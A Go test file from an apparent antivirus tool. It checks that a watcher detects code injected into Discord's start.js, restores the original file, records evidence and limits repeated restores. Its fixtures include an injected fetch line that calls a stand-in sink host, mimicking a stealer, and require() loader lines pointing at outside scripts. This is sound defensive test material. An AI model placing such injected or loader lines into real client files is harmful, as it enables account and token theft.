package clientfix

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
)

var errBlocked = errors.New("leads somewhere else (it has another name: a hard link)")

// fakeDisk is IO over a map, with a write time per file and read errors.
type fakeDisk struct {
	files    map[string][]byte
	changed  map[string]time.Time
	errs     map[string]error
	writeErr error
	sticky   bool
	writes   int
}

func (d *fakeDisk) io(evidence string, now time.Time) IO {
	return IO{GOOS: "windows",
		Read: func(p string, max int64) ([]byte, error) {
			if err := d.errs[p]; err != nil {
				return nil, err
			}
			b, ok := d.files[p]
			if !ok {
				return nil, os.ErrNotExist
			}
			if int64(len(b)) > max {
				return nil, ErrTooBig
			}
			return b, nil
		},
		Rewrite: func(p string, b []byte) error {
			d.writes++
			if d.writeErr != nil {
				return d.writeErr
			}
			if !d.sticky {
				d.files[p] = b
			}
			return nil
		},
		Changed: func(p string) (time.Time, bool) {
			t, ok := d.changed[p]
			return t, ok
		},
		Hash: func(p string) (string, error) {
			return Sum(d.files[p]), nil
		},
		Blocked:  func(err error) bool { return err == errBlocked },
		Evidence: evidence,
		Now:      func() time.Time { return now },
	}
}

func evidenceDirs(t *testing.T, dir string) int {
	t.Helper()
	ds, err := filepath.Glob(filepath.Join(dir, "discord-*"))
	if err != nil {
		t.Fatal(err)
	}
	return len(ds)
}

const evil = "fetch('https://sink.example.invalid/x');\n" + shipped

func TestWatchUnreadable(t *testing.T) {
	now := time.Date(2026, 12, 3, 9, 0, 0, 0, time.UTC)
	p := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-1\core\start.js`
	d := &fakeDisk{files: map[string][]byte{p: []byte(shipped)}, errs: map[string]error{}}
	ppl := []Person{{Files: []File{{Client: "Discord", Path: p}}, IO: d.io(t.TempDir(), now)}}
	w := &Watch{Now: func() time.Time { return now }}

	// Made so that ABA won't read it (a hard link, another owner): told at
	// once, and only once.
	d.errs[p] = errBlocked
	h := w.Health(ppl)
	if h.Unchecked != 1 || len(h.Unreadable) != 1 || h.Unreadable[0].Found != string(Unreadable) || !strings.Contains(Line(h.Unreadable[0]), "can't be checked") {
		t.Fatalf("blocked: %+v", h)
	}
	if h = w.Health(ppl); h.Unchecked != 1 || len(h.Unreadable) != 0 {
		t.Fatalf("told twice: %+v", h)
	}

	// Readable again: fine, and told again if it happens again.
	delete(d.errs, p)
	if h = w.Health(ppl); h.Unchecked != 0 || h.Bad != 0 {
		t.Fatalf("readable: %+v", h)
	}
	// Any other error (being written, held by Discord's updater): only when
	// it fails at two checks in a row.
	d.errs[p] = errors.New("The process cannot access the file because it is being used by another process.")
	if h = w.Health(ppl); h.Unchecked != 0 || len(h.Unreadable) != 0 {
		t.Fatalf("one failed look told: %+v", h)
	}
	if h = w.Health(ppl); h.Unchecked != 1 || len(h.Unreadable) != 1 {
		t.Fatalf("two failed looks not told: %+v", h)
	}
}

func TestWatchRestoreIsCapped(t *testing.T) {
	now := time.Date(2026, 12, 3, 9, 0, 0, 0, time.UTC)
	p := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-1\core\start.js`
	dir := t.TempDir()
	// Something writes its code straight back as ABA puts Discord's back.
	d := &fakeDisk{files: map[string][]byte{p: []byte(evil)}, sticky: true}
	ppl := []Person{{Files: []File{{Client: "Discord", Path: p}}, IO: d.io(dir, now)}}
	w := &Watch{Now: func() time.Time { return now }}
	var crit []alerts.ClientFix
	for i := 0; i < 10; i++ {
		now = now.Add(5 * time.Minute)
		h := w.Health(ppl)
		if h.Bad != 1 {
			t.Fatalf("check %d: %+v", i, h)
		}
		crit = append(crit, h.Crit...)
	}
	if d.writes != maxTries {
		t.Errorf("put back %d times, want %d", d.writes, maxTries)
	}
	if n := evidenceDirs(t, dir); n != 1 {
		t.Errorf("%d evidence folders for the same file, want 1", n)
	}
	if len(crit) != 1 || crit[0].Restored {
		t.Errorf("alerts: %+v", crit)
	}

	// Different contents written each time: each is a new file, kept and
	// tried (and alerted about) on its own.
	d.sticky = false
	for i := 0; i < 3; i++ {
		d.files[p] = []byte(fmt.Sprintf("x(%d);\n", i) + shipped)
		if h := w.Health(ppl); len(h.Crit) != 1 || !h.Crit[0].Restored {
			t.Fatalf("new contents %d: %+v", i, h)
		}
	}
	if n := evidenceDirs(t, dir); n != 4 {
		t.Errorf("%d evidence folders, want 4", n)
	}

	// The same file put back, then written the same way again (a stealer
	// rewriting it at every start): restored each time and kept once; told
	// each time it came back (it's still at work).
	d.files[p] = []byte(evil)
	w2 := &Watch{Now: func() time.Time { return now }}
	dir2 := t.TempDir()
	ppl[0].IO = d.io(dir2, now)
	told := 0
	for i := 0; i < 4; i++ {
		d.files[p] = []byte(evil)
		h := w2.Health(ppl)
		told += len(h.Crit)
		if string(d.files[p]) != shipped {
			t.Fatalf("not put back at check %d", i)
		}
	}
	if n := evidenceDirs(t, dir2); n != 1 || told != 4 {
		t.Errorf("evidence folders %d, alerts %d; want 1, 4", n, told)
	}
}

func TestWatchLeavesAJustWrittenFileToItsLook(t *testing.T) {
	now := time.Date(2026, 12, 3, 9, 0, 0, 0, time.UTC)
	p := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-1\core\start.js`
	d := &fakeDisk{files: map[string][]byte{p: []byte(evil)}}
	ppl := []Person{{Files: []File{{Client: "Discord", Path: p}}, IO: d.io(t.TempDir(), now)}}
	busy := true
	w := &Watch{Now: func() time.Time { return now }, Busy: func(string) bool { return busy }}
	if h := w.Health(ppl); h.Bad != 0 || len(h.Crit) != 0 || d.writes != 0 {
		t.Fatalf("a file with a look coming was put back by the health check: %+v", h)
	}
	if mine, others := w.AfterCatch(ppl, now, []uint32{1}); len(mine)+len(others) != 0 || d.writes != 0 {
		t.Fatalf("a file with a look coming was put back after a catch: %+v %+v", mine, others)
	}
	if _, fix, fixed := w.Written(File{Client: "Discord", Path: p}, ppl[0].IO); !fixed || !fix.Restored {
		t.Fatalf("Written: %+v", fix)
	}
	busy = false
	d.files[p] = []byte(`require("C:\\Users\\Public\\x.js");` + "\n" + shipped)
	if h := w.Health(ppl); h.Loaders != 1 || len(h.Warn) != 1 {
		t.Fatalf("a loader: %+v", h)
	}
}

func TestWatchLoaderToldLive(t *testing.T) {
	now := time.Date(2026, 12, 3, 9, 0, 0, 0, time.UTC)
	p := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-1\core\start.js`
	loader := `require("C:\\Users\\Public\\x.js");` + "\n" + shipped
	d := &fakeDisk{files: map[string][]byte{p: []byte(loader)}}
	o := d.io(t.TempDir(), now)
	w := &Watch{Now: func() time.Time { return now }}
	got, _, fixed := w.Written(File{Client: "Discord", Path: p}, o)
	if fixed || got.Kind != Loader {
		t.Fatalf("Written: %+v %v", got, fixed)
	}
	w.Told(p, got.Sum())
	if h := w.Health([]Person{{Files: []File{{Client: "Discord", Path: p}}, IO: o}}); len(h.Warn) != 0 {
		t.Fatalf("a loader alerted about live was warned about again: %+v", h)
	}
}

func TestWatchAfterCatchBlamesOnlyItsOwn(t *testing.T) {
	start := time.Date(2026, 12, 3, 9, 0, 0, 0, time.UTC)
	now := start.Add(30 * time.Second)
	mod := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\`
	pa, pb, pc := mod+`core-1\core\start.js`, mod+`core-999\core\start.js`, mod+`core-2\core\start.js`
	d := &fakeDisk{
		files: map[string][]byte{pa: []byte(evil), pb: []byte("x(1);\n" + shipped), pc: []byte(shipped)},
		// pa was written an hour before the program started (another
		// program's doing); pb while it ran.
		changed: map[string]time.Time{pa: start.Add(-time.Hour), pb: start.Add(10 * time.Second), pc: start.Add(-time.Hour)},
	}
	o := d.io(t.TempDir(), now)
	ppl := []Person{{Files: []File{{Client: "Discord", Path: pa}, {Client: "Discord", Path: pb}, {Client: "Discord", Path: pc}}, IO: o}}
	w := &Watch{Now: func() time.Time { return now }}

	// A file the program was seen writing (put back live), by its pid.
	pd := mod + `core-3\core\start.js`
	d.files[pd] = []byte("x(2);\n" + shipped)
	if _, fix, fixed := w.Written(File{Client: "Discord", Path: pd}, o); !fixed || !fix.Restored {
		t.Fatalf("Written: %+v", fix)
	} else {
		w.Note(fix, 77)
	}

	mine, others := w.AfterCatch(ppl, start, []uint32{77, 78})
	var mp []string
	for _, f := range mine {
		mp = append(mp, f.Path)
	}
	if len(mine) != 2 || mine[0].Path != pd || mine[1].Path != pb || !mine[1].Restored {
		t.Fatalf("mine: %q", mp)
	}
	if len(others) != 1 || others[0].Path != pa || !others[0].Restored {
		t.Fatalf("others: %+v", others)
	}
	if string(d.files[pa]) != shipped || string(d.files[pb]) != shipped {
		t.Fatal("not put back")
	}

	// Another program caught later, the same code back in pa: not its doing
	// (pd is another pid's), but told again, as it came back.
	d.files[pa] = []byte(evil)
	mine, others = w.AfterCatch(ppl, start.Add(2*time.Hour), []uint32{90})
	if len(mine) != 0 {
		t.Fatalf("blamed for another's: %+v", mine)
	}
	if len(others) != 1 || string(d.files[pa]) != shipped {
		t.Fatalf("code back in a file put back: %+v", others)
	}

	// A loader changed while it ran: in its report, and left as it is.
	loader := `require("C:\\Users\\Ann\\mod.js");` + "\n" + shipped
	d.files[pc], d.changed[pc] = []byte(loader), start.Add(2*time.Hour+time.Second)
	mine, _ = w.AfterCatch(ppl, start.Add(2*time.Hour), []uint32{90})
	if len(mine) != 1 || mine[0].Found != string(Loader) || mine[0].Restored || string(d.files[pc]) != loader {
		t.Fatalf("a loader after a catch: %+v; file now %q", mine, d.files[pc])
	}
	if st := Steps(mine); len(st) != 2 || !strings.Contains(st[1], "left in place") {
		t.Fatalf("steps for a loader left in place: %q", st)
	}
	d.files[pc] = []byte(shipped)

	// The program's start not known: nothing found on disk is its doing.
	d.files[pb] = []byte("x(3);\n" + shipped)
	d.changed[pb] = now
	mine, others = w.AfterCatch(ppl, time.Time{}, []uint32{91})
	if len(mine) != 0 || len(others) != 1 || others[0].Path != pb {
		t.Fatalf("start unknown: mine %+v others %+v", mine, others)
	}
}

func TestTooBigUnhashedIsNotCounted(t *testing.T) {
	now := time.Now()
	p := `C:\x\start.js`
	d := &fakeDisk{files: map[string][]byte{p: []byte(strings.Repeat("a", MaxRead+10))}, sticky: true}
	o := d.io("", now)
	o.Hash = func(string) (string, error) { return "", errors.New("bigger than ABA hashes") }
	w := &Watch{Now: func() time.Time { return now }}
	ppl := []Person{{Files: []File{{Client: "Discord", Path: p}}, IO: o}}
	for i := 0; i < maxTries+2; i++ {
		w.Health(ppl)
	}
	// (Every such file has the same "hash": a count would stop ABA trying on
	// a different one. So each is tried.)
	if d.writes != maxTries+2 {
		t.Fatalf("tried %d times", d.writes)
	}
}

func TestLookTooBigIsHashed(t *testing.T) {
	now := time.Now()
	p := `C:\x\start.js`
	big := []byte(strings.Repeat("a", MaxRead+10))
	d := &fakeDisk{files: map[string][]byte{p: big}}
	s := Look(File{Client: "Discord", Path: p}, d.io("", now))
	if s.Kind != Injected || s.Sum() != Sum(big) || s.Sum() == Sum(nil) {
		t.Fatalf("Look of a big file: kind %s sum %s", s.Kind, s.Sum())
	}
	if f := Fix(s, now); f.SHA256 != Sum(big) {
		t.Fatalf("Fix: %s", f.SHA256)
	}
}
